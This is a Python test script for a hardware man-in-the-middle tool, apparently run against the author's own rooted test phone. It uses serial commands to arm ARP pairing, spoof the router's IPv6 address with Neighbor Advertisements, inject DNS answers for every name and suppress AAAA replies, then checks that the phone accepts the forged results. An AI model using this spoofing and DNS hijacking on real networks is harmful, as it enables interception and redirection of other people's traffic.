#!/usr/bin/env python3
"""Vandeta 1.6: the IPv6 DNS answer path, end to end on a real phone.

t57 proves the frames. This driver proves the *path* with the rooted test phone
(SM-A310F, adb + Magisk) as the client and the MITM payload armed on the board:

  1. the board claims the router's IPv6 address with an unsolicited Neighbor
     Advertisement, and the phone's own neighbour table shows the flip - this is
     the step that used to be missing, so a dual-stack client's DNS went to the
     router and the engine saw `queries=0`;
  2. a DNS A query sent over IPv6 to the resolver the client believes in is
     answered by the board with the rule's address, and the phone's kernel
     accepts it (a wrong UDP checksum is dropped silently, so the JSON reply is
     itself the checksum proof);
  3. an AAAA query gets an empty NOERROR, which is what pushes the client back
     to the IPv4/TCP path the engine can intercept;
  4. `mitm stop` gives the next hop back to the real router (restore NA).

The query is generated on the phone by Termux's python3, because this network
hands out an IPv4 resolver only (`DnsAddresses: /192.168.1.1`): a system resolver
would never exercise the IPv6 path. The packet is a normal UDP/53 query to the
default router's link-local address, i.e. exactly what a phone on an RDNSS or
DHCPv6 network sends.

    ~/.platformio/penv/bin/python tools/tests/t58_mitm_ipv6_live.py [/dev/ttyACM0]

Run it under FREEBUFF/tools/devlock.sh (one port open only).
"""
import ipaddress
import json
import os
import re
import subprocess
import sys
import time

import serial

PORT = sys.argv[1] if len(sys.argv) > 1 else "/dev/ttyACM0"
PHONE_PY = "/data/data/com.termux/files/usr/bin/python3"
CLIENT = "/data/local/tmp/q6dns.py"
BOARD_DNS_ANSWER = "192.0.2.7"

passes = 0
fails = 0
skips = 0


def check(ok, what, detail=""):
    global passes, fails
    if ok:
        passes += 1
        print("  PASS  " + what)
    else:
        fails += 1
        print("  FAIL  " + what + (("  [" + detail + "]") if detail else ""))
    return ok


def skip(what, why):
    global skips
    skips += 1
    print("  SKIP  " + what + "  [" + why + "]")


def adb(cmd, timeout=25):
    """Run one command as root on the phone."""
    r = subprocess.run(
        ["adb", "shell", "su -c " + "'" + cmd.replace("'", "'\\''") + "'"],
        capture_output=True, text=True, timeout=timeout,
    )
    return (r.stdout or "") + (r.stderr or "")


CLIENT_SRC = r'''
import json, random, socket, struct, sys, time
resolver, name, qtype, iface, timeout = sys.argv[1], sys.argv[2], int(sys.argv[3]), sys.argv[4], float(sys.argv[5])
def enc(n):
    out = b""
    for label in n.strip(".").split("."):
        out += bytes([len(label)]) + label.encode()
    return out + b"\x00"
txid = random.randrange(1, 0xFFFF)
query = struct.pack(">HHHHHH", txid, 0x0100, 1, 0, 0, 0) + enc(name) + struct.pack(">HH", qtype, 1)
s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
s.settimeout(timeout)
idx = socket.if_nametoindex(iface)
res = {"txid": txid, "qtype": qtype, "name": name, "resolver": resolver}
t0 = time.time()
try:
    s.sendto(query, (resolver, 53, 0, idx))
    data, src = s.recvfrom(4096)
except OSError as e:
    res["received"] = False
    res["error"] = str(e)
    print(json.dumps(res))
    sys.exit(3)
res["received"] = True
res["rtt_ms"] = int((time.time() - t0) * 1000)
res["len"] = len(data)
res["src"] = src[0]
res["src_port"] = src[1]
res["txid_match"] = struct.unpack(">H", data[:2])[0] == txid
flags, qd, an = struct.unpack(">HHH", data[2:8])
res.update(qr=bool(flags & 0x8000), ra=bool(flags & 0x80), rcode=flags & 0xF, qd=qd, an=an)
off = 12
for _ in range(qd):
    while data[off] != 0:
        off += data[off] + 1
    off += 5
answers = []
for _ in range(an):
    if data[off] & 0xC0 == 0xC0:
        off += 2
    else:
        while data[off]:
            off += data[off] + 1
        off += 1
    rtype, rclass, ttl, rdlen = struct.unpack(">HHIH", data[off:off + 10])
    off += 10
    rdata = data[off:off + rdlen]
    off += rdlen
    if rtype == 1 and rdlen == 4:
        answers.append({"type": 1, "ttl": ttl, "a": ".".join(str(b) for b in rdata)})
    else:
        answers.append({"type": rtype, "ttl": ttl, "rdlen": rdlen})
res["answers"] = answers
print(json.dumps(res))
'''


class Board:
    def __init__(self, port):
        self.s = serial.Serial(port, 115200, timeout=0.05)
        self.s.dtr = True
        self.s.rts = False
        time.sleep(8)  # the CDC port resets the board
        self.s.reset_input_buffer()

    def read(self, secs):
        end = time.time() + secs
        buf = b""
        while time.time() < end:
            chunk = self.s.read(4096)
            if chunk:
                buf += chunk
        return buf.decode("utf-8", "replace")

    def cmd(self, line, secs=1.2):
        self.s.write((line + "\n").encode())
        self.s.flush()
        return self.read(secs)

    def close(self):
        try:
            self.s.close()
        except Exception:
            pass


def field(text, name):
    m = re.search(r"\b%s=(\S+)" % re.escape(name), text)
    return m.group(1) if m else None


def neigh(ll):
    """The phone's lladdr for one IPv6 neighbour ('' when absent)."""
    out = adb("ip -6 neigh show " + ll)
    m = re.search(r"lladdr (\S+)", out)
    return m.group(1) if m else ""


def wait_neigh(ll, want, secs=12.0):
    last = ""
    end = time.time() + secs
    while time.time() < end:
        last = neigh(ll)
        if last == want:
            return last
        time.sleep(0.5)
    return last


def phone_query(resolver, name, qtype, timeout=3.0):
    out = adb(
        "%s %s %s %s %d wlan0 %s" % (PHONE_PY, CLIENT, resolver, name, qtype, timeout),
        timeout=20,
    )
    for line in reversed(out.strip().splitlines()):
        line = line.strip()
        if line.startswith("{"):
            try:
                return json.loads(line)
            except ValueError:
                pass
    return {"received": False, "error": out.strip()[-200:]}


# ---------------------------------------------------------------------- setup
print("== bring-up")
board = Board(PORT)
board.cmd("usbdebug on", 1.0)
board.cmd("wifi on", 1.0)
board.cmd("mitm stop", 1.5)

board_ip = None
status = ""
for _ in range(20):
    time.sleep(2)
    status = board.cmd("mitm status", 1.2)
    ip = field(status, "station")
    if ip and ip != "down":
        board_ip = ip
        break
if not check(bool(board_ip), "board joined the LAN", status.strip()[-160:]):
    board.close()
    raise SystemExit(1)
print("  board %s" % board_ip)

import tempfile

fd, local = tempfile.mkstemp(prefix="q6dns_", suffix=".py")
with os.fdopen(fd, "w") as fh:
    fh.write(CLIENT_SRC)
subprocess.run(["adb", "push", local, CLIENT], capture_output=True)
os.remove(local)

phone_ip = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", adb("ip -4 addr show wlan0"))
phone_ip = phone_ip.group(1) if phone_ip else None
if not check(bool(phone_ip), "phone has a wlan0 address"):
    board.close()
    raise SystemExit(1)

# Android keeps the default routes in the app network namespace, so `ip -6 route
# show default` is empty in a root shell even on a working dual-stack network.
# `dumpsys connectivity` prints the namespace's own link properties, and that
# default route is the address the ND claim has to move. (The `router` flag in
# the neighbour table is not usable as the test's own input: a claim clears it.)
route = adb("dumpsys connectivity")
m = re.search(r"::/0 -> (\S+) wlan0", route)
if not check(bool(m), "phone has an IPv6 default route", route.strip()[:200]):
    board.close()
    raise SystemExit(1)
router_ll = m.group(1)
print("  phone %s  router %s" % (phone_ip, router_ll))

# The board's MAC has to come from the phone's own ARP table: a ping from the
# host only warms the host's cache.
board_mac = ""
for _ in range(5):
    addr = re.search(r"lladdr (\S+)", adb("ip neigh show " + board_ip))
    if addr:
        board_mac = addr.group(1)
        break
    adb("ping -c1 -W1 " + board_ip, timeout=15)
    time.sleep(0.5)
if not check(bool(board_mac), "board MAC read from the phone"):
    board.close()
    raise SystemExit(1)
print("  board mac %s" % board_mac)

# Cold cache: drop whatever the last run left behind and let the phone resolve
# the router itself. This is the baseline the claim has to move, and it cannot
# be read from the entry as it happens to be - a previous claim would make the
# board's own MAC look like the real router.
adb("ip -6 neigh del %s dev wlan0" % router_ll)
adb("ping6 -c1 -W1 %s%%wlan0" % router_ll, timeout=20)
real_router = neigh(router_ll)
if not real_router:
    # The root shell lives in Android's default network namespace: link-local
    # still works, but fall back to the host's own ARP for the router's LAN MAC
    # (the link-local is its EUI-64).
    host = subprocess.run(["ip", "neigh", "show", "192.168.1.1"], capture_output=True, text=True).stdout
    h = re.search(r"lladdr (\S+)", host)
    if h:
        mac = bytes(int(x, 16) for x in h.group(1).split(":"))
        guess = ipaddress.IPv6Address(
            b"\xfe\x80" + bytes(6) + bytes([mac[0] ^ 0x02, mac[1], mac[2], 0xFF, 0xFE, mac[3], mac[4], mac[5]])
        )
        if guess == ipaddress.IPv6Address(router_ll):
            real_router = h.group(1)
if not check(bool(real_router), "real router MAC for the link-local", neigh(router_ll) or "no entry"):
    board.close()
    raise SystemExit(1)
if not check(real_router != board_mac, "baseline entry is the router, not the board", real_router):
    skip("rest of the run", "the phone still points at the board from an earlier run")
    board.close()
    raise SystemExit(1)
print("  router mac %s" % real_router)

# ------------------------------------------------------------------- the run
print("== ND claim (the router's IPv6 address moves onto the board)")
out = board.cmd("dnsinject clear", 1.0)
check("ok=1" in out or "cleared" in out.lower() or out.strip() == "", "rules cleared", out.strip()[-120:])
out = board.cmd("dnsinject rule * " + BOARD_DNS_ANSWER, 1.2)
check("ok=1" in out, "DNS rule installed", out.strip()[-160:])
out = board.cmd("dnsinject arp " + phone_ip, 14)
if not check(bool(re.search(r"arp ok=1", out)), "ARP pair armed", out.strip()[-200:]):
    board.close()
    raise SystemExit(1)

# The claim is only sent while a rule set is armed, so the engine starts here,
# before waiting for the neighbour entry to move.
board.cmd("dnsinject start", 1.5)
claimed = wait_neigh(router_ll, board_mac, 14.0)
check(claimed == board_mac, "phone's IPv6 next hop moved to the board", claimed or "no entry")
status = board.cmd("mitm status", 1.2)
na = field(status, "ipv6Na")
check(na is not None and int(na) > 0, "board reports Neighbor Advertisements sent", str(na))

print("== DNS over IPv6, answered by the board")
tag = "%04x" % (time.time_ns() & 0xFFFF)
name = "v6-%s.example" % tag
reply = phone_query(router_ll, name, 1)
if not check(reply.get("received") is True, "the phone received an answer over IPv6",
             str(reply.get("error", reply))):
    status = board.cmd("mitm status", 1.2)
    print("  " + status.strip().splitlines()[-1])
    board.close()
    raise SystemExit(1)
print("  " + json.dumps(reply))
check(reply.get("txid_match") is True, "answer matches the transaction id", str(reply.get("txid")))
check(reply.get("src") == router_ll, "answer comes from the resolver that was asked", str(reply.get("src")))
check(reply.get("src_port") == 53, "answer comes from port 53", str(reply.get("src_port")))
check(reply.get("qr") is True and reply.get("rcode") == 0, "NOERROR response",
      "qr=%s rcode=%s" % (reply.get("qr"), reply.get("rcode")))
check(reply.get("an") == 1, "one answer record", str(reply.get("an")))
ans = reply.get("answers") or []
check(bool(ans) and ans[0].get("a") == BOARD_DNS_ANSWER,
      "the phone resolved the name to the rule's address", str(ans))
check(bool(ans) and ans[0].get("ttl") == 5, "answer carries the default 5 s TTL", str(ans))

print("== TTL follows the tunable")
board.cmd("tune set mitm.dns_ttl 30", 1.0)
reply30 = phone_query(router_ll, "v6-%s-b.example" % tag, 1)
board.cmd("tune set mitm.dns_ttl 5", 1.0)
ans30 = reply30.get("answers") or []
check(reply30.get("received") is True and bool(ans30) and ans30[0].get("ttl") == 30,
      "next answer carries the tuned 30 s TTL", str(ans30))
check(bool(ans30) and ans30[0].get("a") == BOARD_DNS_ANSWER, "rule still applies after the change", str(ans30))

print("== AAAA is suppressed (forces the IPv4/TCP path)")
reply6 = phone_query(router_ll, "v6-%s-c.example" % tag, 28)
check(reply6.get("received") is True, "AAAA query answered over IPv6", str(reply6.get("error", "")))
check(reply6.get("rcode") == 0 and reply6.get("an") == 0,
      "empty NOERROR, so the client falls back to IPv4", "rcode=%s an=%s" % (reply6.get("rcode"), reply6.get("an")))

status = board.cmd("mitm status", 1.2)
answers = field(status, "ipv6Answers")
seen = field(status, "ipv6Dns")
check(answers is not None and int(answers) >= 3, "ipv6Answers counted the three replies", str(answers))
check(seen is not None and int(seen) >= 3, "ipv6Dns counted the queries", str(seen))
check(field(status, "dnsRules") not in (None, "0"), "the rule set is loaded", str(field(status, "dnsRules")))

print("== stop gives the next hop back")
out = board.cmd("mitm stop", 2.0)
check("pairs=0" in out, "mitm stop cleared the pairs", out.strip()[-200:])
restored = wait_neigh(router_ll, real_router, 12.0)
check(restored == real_router, "phone's IPv6 next hop is the real router again", restored or "no entry")
reply_after = phone_query(router_ll, "v6-%s-d.example" % tag, 1, 2.0)
check(reply_after.get("received") is not True or reply_after.get("src") == router_ll,
      "a query after the run reaches the real resolver", str(reply_after)[:160])

board.cmd("dnsinject clear", 1.0)
board.cmd("tune set mitm.dns_ttl 5", 0.8)
board.close()

print("\n%d passed, %d failed, %d skipped" % (passes, fails, skips))
sys.exit(1 if fails else 0)
